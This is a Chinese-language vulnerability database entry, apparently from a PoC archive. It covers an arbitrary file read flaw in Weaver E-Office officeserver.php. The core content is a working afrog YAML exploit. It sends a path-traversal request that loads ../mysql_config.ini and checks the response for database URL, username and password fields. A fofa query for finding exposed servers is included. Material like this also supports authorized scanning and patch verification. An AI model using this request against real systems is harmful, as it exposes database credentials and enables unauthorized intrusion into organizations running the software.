---
title: 'e-cology-e-office-officeserver-file-read: 泛微OA E-Office officeserver.php 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: 泛微OA E Office
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/e-cology-e-office-officeserver-file-read.yaml
biupoc_url: https://poc.biu.life/ti/pCveGSzpUF9mor6wlmli_fohncF0xALsFV1A_mTWk-NZfRJmU_JzrGi9BGI9Ha2NKDpfBo7t0PKuI5W1CrtzXdyczEaZj79-LQpmFe8TEu2mfGfvSgJ0dxlXRkbsT2fE5lLJZGzYXVnQIz4i5w
references:
- https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E6%B3%9B%E5%BE%AEOA%20E-Office%20officeserver.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Office%20officeserver.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://mrxn.net/jswz/eoffice-iWebOffice-OfficeServer-fileread.html
- https://qkl.seebug.org/vuldb/ssvid-90461
- https://cn-sec.com/archives/1460956.html
- https://www.cnblogs.com/pursue-security/p/17775896.html
- https://mrxn.net/jswz/eoffice-iWebOffice-OfficeServer2-fileread.html
- https://developer.aliyun.com/article/1333032
---

# e-cology-e-office-officeserver-file-read: 泛微OA E-Office officeserver.php 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pCveGSzpUF9mor6wlmli_fohncF0xALsFV1A_mTWk-NZfRJmU_JzrGi9BGI9Ha2NKDpfBo7t0PKuI5W1CrtzXdyczEaZj79-LQpmFe8TEu2mfGfvSgJ0dxlXRkbsT2fE5lLJZGzYXVnQIz4i5w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：泛微OA E Office
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

泛微OA E-Office officeserver.php文件存在任意文件读取漏洞，攻击者通过漏洞可以下载服务器上的任意文件fofa: app="泛微-EOffice"

## PoC

```yaml
id: e-cology-e-office-officeserver-file-read

info:
  name: 泛微OA E-Office officeserver.php 任意文件读取漏洞
  author: zan8in
  severity: critical
  description: |-
    泛微OA E-Office officeserver.php文件存在任意文件读取漏洞，攻击者通过漏洞可以下载服务器上的任意文件
    fofa: app="泛微-EOffice"
  tags: ecology,file-read
  created: 2023/06/23

rules:
  r0:
    request:
      method: GET
      path: /iweboffice/officeserver.php?OPTION=LOADFILE&FILENAME=../mysql_config.ini
    expression: response.status == 200 && response.body.bcontains(b'dataurl') && response.body.bcontains(b'datauser') && response.body.bcontains(b'datapassword') && response.body.bcontains(b'dataname')
expression: r0()
```

独立文件：[`pocs/2025/2025_e-cology-e-office-officeserver-file-read-泛微oa-e-office-officeserver-php-任意文件读取漏洞.yaml`](../../pocs/2025/2025_e-cology-e-office-officeserver-file-read-泛微oa-e-office-officeserver-php-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/e-cology-e-office-officeserver-file-read.yaml
- https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E6%B3%9B%E5%BE%AEOA%20E-Office%20officeserver.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Office%20officeserver.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://mrxn.net/jswz/eoffice-iWebOffice-OfficeServer-fileread.html
- https://qkl.seebug.org/vuldb/ssvid-90461
- https://cn-sec.com/archives/1460956.html
- https://www.cnblogs.com/pursue-security/p/17775896.html
- https://mrxn.net/jswz/eoffice-iWebOffice-OfficeServer2-fileread.html
- https://developer.aliyun.com/article/1333032
